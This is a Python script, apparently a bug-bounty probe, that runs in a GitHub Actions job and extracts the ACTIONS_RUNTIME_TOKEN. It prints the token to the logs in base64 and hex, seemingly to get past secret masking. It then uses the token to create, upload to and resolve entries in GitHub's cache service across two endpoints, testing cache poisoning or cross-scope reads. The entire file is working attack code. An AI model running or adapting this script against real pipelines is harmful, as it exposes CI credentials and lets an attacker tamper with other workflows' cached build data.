import os, json, base64, hashlib, urllib.request, urllib.error

TARGET = 'https://actions-results-receiver-production.githubapp.com'

def b64d(s):
    s = s + '=' * (-len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))

tok = os.environ.get('ACTIONS_RUNTIME_TOKEN', '')
print("HAS_TOKEN", bool(tok), "LEN", len(tok))
payload = {}
if tok:
    parts = tok.split('.')
    payload = b64d(parts[1])
    print("JWT_PAYLOAD", json.dumps(payload))
    print("SCP", payload.get('scp', ''))
    print("TOKEN_B64", base64.b64encode(tok.encode()).decode())
    print("TOKEN_HEX", tok.encode().hex())
    print("TOKEN_SHA256", hashlib.sha256(tok.encode()).hexdigest())

MODE = os.environ.get('MODE', 'probe')
BASE_SEL = os.environ.get('BASE', 'env')
KEY = os.environ.get('CACHE_KEY', 'bbtest-key')
VERSION = os.environ.get('CACHE_VERSION', 'v1')
CANARY = os.environ.get('CANARY', 'bbtest-canary').encode()
ENV_RESULTS = os.environ.get('ACTIONS_RESULTS_URL', '').rstrip('/')
print("MODE", MODE, "BASE_SEL", BASE_SEL, "KEY", KEY, "VERSION", VERSION,
      "ENV_RESULTS", ENV_RESULTS,
      "SHA256_CANARY", hashlib.sha256(CANARY).hexdigest(), "LEN_CANARY", len(CANARY))
print("GITHUB_RUN_ID", os.environ.get('GITHUB_RUN_ID'), "GITHUB_JOB", os.environ.get('GITHUB_JOB'),
      "REPO", os.environ.get('GITHUB_REPOSITORY'), "REF", os.environ.get('GITHUB_REF'),
      "REPOSITORY_ID", payload.get('repository_id'))

def twirp(base, method, body):
    url = base.rstrip('/') + '/twirp/github.actions.results.api.v1.CacheService/' + method
    data = json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, method='POST', headers={
        'Authorization': 'Bearer ' + tok,
        'Content-Type': 'application/json',
    })
    try:
        with urllib.request.urlopen(req, timeout=90) as r:
            txt = r.read().decode(errors='replace')
            print("TWIRP", base, method, r.status, txt)
            return r.status, txt
    except urllib.error.HTTPError as e:
        txt = e.read().decode(errors='replace')
        print("TWIRP", base, method, e.code, txt)
        return e.code, txt
    except Exception as e:
        print("TWIRP", base, method, "EXC", repr(e))
        return 0, ''

def http_get(url):
    req = urllib.request.Request(url, method='GET')
    try:
        with urllib.request.urlopen(req, timeout=120) as r:
            return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def get_dl(base):
    st, txt = twirp(base, 'GetCacheEntryDownloadURL', {'key': KEY, 'restore_keys': [], 'version': VERSION})
    if st == 200:
        j = json.loads(txt)
        print("GET_OK", base, j.get('ok'), "MATCHED_KEY", j.get('matched_key'))
        dl = j.get('signed_download_url') or j.get('signedDownloadUrl')
        if dl:
            gs, gb = http_get(dl)
            print("DOWNLOAD", base, gs, "len", len(gb), "sha256", hashlib.sha256(gb).hexdigest(),
                  "matches_canary", hashlib.sha256(gb).hexdigest() == hashlib.sha256(CANARY).hexdigest(),
                  "body", gb[:200])
    return st

if tok and ENV_RESULTS:
    bases = [('env', ENV_RESULTS)] if BASE_SEL == 'env' else [('target', TARGET)]
    other = ENV_RESULTS if BASE_SEL != 'env' else TARGET
    main_base = bases[0][1]
    if MODE in ('seed', 'seedt'):
        st, txt = twirp(main_base, 'CreateCacheEntry', {'key': KEY, 'version': VERSION})
        if st == 200:
            j = json.loads(txt)
            url = j.get('signed_upload_url') or j.get('signedUploadUrl')
            print("UPLOAD_URL_LEN", len(url or ''))
            if url:
                put = urllib.request.Request(url, data=CANARY, method='PUT', headers={
                    'x-ms-blob-type': 'BlockBlob',
                    'x-ms-version': '2020-10-02',
                    'Content-Type': 'application/octet-stream',
                })
                try:
                    with urllib.request.urlopen(put, timeout=120) as r:
                        print("UPLOAD", r.status, r.read().decode(errors='replace')[:200])
                except urllib.error.HTTPError as e:
                    print("UPLOAD_ERR", e.code, e.read().decode(errors='replace')[:500])
                st2, txt2 = twirp(main_base, 'FinalizeCacheEntryUpload', {'key': KEY, 'version': VERSION, 'size_bytes': str(len(CANARY))})
                print("FINALIZE_STATUS", st2)
        get_dl(main_base)
        print("--- cross-base resolve ---")
        get_dl(other)
    elif MODE in ('read', 'readt'):
        get_dl(main_base)
        print("--- cross-base resolve ---")
        get_dl(other)
    else:
        print("probe mode only")
else:
    print("no token or results url; skipping twirp")
